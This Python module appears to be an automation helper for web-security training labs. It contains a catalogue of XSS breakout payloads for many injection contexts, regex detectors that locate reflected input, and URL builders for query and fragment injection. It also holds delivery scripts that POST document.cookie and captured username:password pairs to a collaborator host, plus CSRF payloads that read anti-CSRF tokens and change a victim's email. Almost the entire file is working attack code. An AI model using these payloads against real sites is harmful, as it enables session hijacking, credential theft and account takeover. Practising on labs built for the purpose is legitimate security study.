from __future__ import annotations

import re
from typing import Callable, NamedTuple
from urllib.parse import quote, urlencode

MARKER = "xSsPr0be9"
ALERT = "alert(1)"


# --- breakout payloads: one {js}-holed template per technique --------------

BREAKOUTS: dict[str, list[str]] = {
    "html-text": ["<img src=1 onerror={js}>", "<svg onload={js}>", "<script>{js}</script>"],
    "csp": ["<script>{js}</script>"],
    "href": ["javascript:{js}"],
    "attribute": ['"><img src=1 onerror={js}>', '"><svg onload={js}>', '"><script>{js}</script>',
                  "'><img src=1 onerror={js}>", "'><svg onload={js}>", "'><script>{js}</script>"],
    "attribute-event": ['" autofocus onfocus="{js}', "' autofocus onfocus='{js}"],
    "accesskey": ["'accesskey='x'onclick='{js}", '"accesskey="x"onclick="{js}'],
    "select": ['"></select><img src=1 onerror={js}>', '"></select><svg onload={js}>', '"></select><script>{js}</script>',
               "'></select><img src=1 onerror={js}>", "'></select><svg onload={js}>", "'></select><script>{js}</script>"],
    "template-literal": ["${{{js}}}"],
    "js-url": ["'}},x=x=>{{throw/**/onerror=alert,1337}},toString=x,window+'',{{x:'"],
    "script-string": ["</script><img src=1 onerror={js}>", "</script><svg onload={js}>", "</script><script>{js}</script>",
                      "';{js}//", "\";{js}//", "'-{js}-'", "\\'-{js}//", "\\';{js}//"],
    "angular": ["{{{{$on.constructor('{js}')()}}}}", "{{{{constructor.constructor('{js}')()}}}}"],
    "eval": ['\\"-{js}}}//', '"-{js}}}//', "'-{js}}}//"],
    "stored": ["<><img src=1 onerror={js}>", "<><svg onload={js}>", "<><script>{js}</script>"],
    "svg-onbegin": ["<svg><animatetransform onbegin={js}>"],
    "svg-animate": ["<svg><a><animate attributeName=href values=javascript:{js} /><text x=20 y=20>Click me</text></a></svg>"],
    "custom-tag": ["<xss id=x onfocus={js} tabindex=1>"],
    "onclick": ["https://x?&apos;-{js}-&apos;", "https://x?&apos;;{js}//"],
}

# auto-search order; excludes manual-only contexts (e.g. onclick)
CANDIDATES = ["html-text", "csp", "href", "attribute", "attribute-event", "accesskey",
              "select", "template-literal", "js-url", "script-string", "angular",
              "eval", "stored", "svg-onbegin", "svg-animate", "custom-tag"]


def payloads(name: str, js: str = ALERT) -> list[str]:
    return [b.format(js=js) for b in BREAKOUTS[name]]


# --- raw-reflection classification -----------------------------------------

_DETECT = {
    "html-text": r">[^<>]*{m}",
    "csp": r">[^<>]*{m}",
    "href": r"""href\s*=\s*["'][^"'<>]*{m}""",
    "attribute": r"""=["'][^"'<>]*{m}""",
    "attribute-event": r"""=["'][^"'<>]*{m}""",
    "accesskey": r"""=["'][^"'<>]*{m}""",
    "select": r"(?is)<select\b[^>]*>(?:(?!</select>).)*{m}",
    "template-literal": r"`[^`]*{m}",
    "script-string": r"(?is)<script\b[^>]*>(?:(?!</script>).)*{m}",
    "angular": r"ng-app",
}
DETECT = {name: re.compile(p.format(m=re.escape(MARKER))) for name, p in _DETECT.items()}


def ranked(dom: str) -> list[str]:
    hit = [n for n in CANDIDATES if n in DETECT and DETECT[n].search(dom)]
    return hit + [n for n in CANDIDATES if n not in hit]


def matched(dom: str) -> list[str]:
    return [n for n in CANDIDATES if n in DETECT and DETECT[n].search(dom)]


def around(text: str, needle: str = MARKER, width: int = 60) -> list[str]:
    out, i = [], text.find(needle)
    while i != -1:
        out.append(text[max(0, i - width):i + len(needle) + width])
        i = text.find(needle, i + 1)
    return out


# --- input sources: where the value enters the page ------------------------

def _query(path: str, param: str, value: str, base: dict | None = None, frag: str = "") -> str:
    params = dict(base or {})
    params[param] = value
    url = f"{path}?{urlencode(params, quote_via=quote)}"
    return f"{url}#{frag}" if frag else url


def _fragment(path: str, param: str, value: str, base: dict | None = None) -> str:
    qs = f"?{urlencode(base, quote_via=quote)}" if base else ""
    return f"{path}{qs}#{value}"


def _fragment_prime(path: str, base: dict | None = None) -> str:
    return f"{path}?{urlencode(base)}" if base else path


class Source(NamedTuple):
    name: str
    url: Callable[..., str]
    prime: Callable[..., str | None] = lambda path, base=None: None
    blind: bool = False
    auto: bool = True


SOURCES = [
    Source("query", lambda p, par, v, base=None: _query(p, par, v, base)),
    Source("fragment", lambda p, par, v, base=None: _fragment(p, par, v, base)),
    Source("query-focus", lambda p, par, v, base=None: _query(p, par, v, base, frag="x")),
    Source("hashchange", lambda p, par, v, base=None: _fragment(p, par, v, base),  _fragment_prime, blind=True, auto=False),
]
SOURCE = {s.name: s for s in SOURCES}
AUTO_SOURCES = [s for s in SOURCES if s.auto]


# --- delivery vectors: lab-specific JS posted to a sink --------------------

EXFIL_COOKIE = "<script>fetch('{collab}',{{method:'POST',mode:'no-cors',body:document.cookie}});</script>"
EXFIL_PASSWORD = (
    "<input name=username id=username>"
    "<input type=password name=password onchange=\""
    "if(this.value.length)fetch('{collab}',"
    "{{method:'POST',mode:'no-cors',body:username.value+':'+this.value}});\">"
)
CSRF_CHANGE_EMAIL = """<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {{
    var token = this.responseText.match(/name="csrf" value="(\\w+)"/)[1];
    var changeReq = new XMLHttpRequest();
    changeReq.open('post', '/my-account/change-email', true);
    changeReq.send('csrf='+token+'&email={email}')
}};
</script>"""
STEAL_CSRF_TOKEN = r"""<body>
<script>
const academyFrontend = "__LAB__";
const exploitServer = "__ES__";

const url = new URL(location);
const csrf = url.searchParams.get('csrf');

if (csrf) {
    const form = document.createElement('form');
    const email = document.createElement('input');
    const token = document.createElement('input');

    token.name = 'csrf';
    token.value = csrf;

    email.name = 'email';
    email.value = '__EMAIL__';

    form.method = 'post';
    form.action = `${academyFrontend}my-account/change-email`;
    form.append(email);
    form.append(token);
    document.documentElement.append(form);
    form.submit();
} else {
    location = `${academyFrontend}my-account?email=blah@blah%22%3E%3Cbutton+class=button%20formaction=${exploitServer}%20formmethod=get%20type=submit%3EClick%20me%3C/button%3E`;
}
</script>
</body>"""


def comment_vector(name: str, *, collab: str = "", email: str = "") -> str:
    if name == "cookie":
        return EXFIL_COOKIE.format(collab=collab)
    if name == "password":
        return EXFIL_PASSWORD.format(collab=collab)
    if name == "csrf":
        return CSRF_CHANGE_EMAIL.format(email=email)
    raise SystemExit(f"unknown comment vector: {name}")


def steal_csrf_token(lab: str, exploit: str, email: str) -> str:
    return (STEAL_CSRF_TOKEN.replace("__LAB__", lab)
            .replace("__ES__", exploit)
            .replace("__EMAIL__", email))
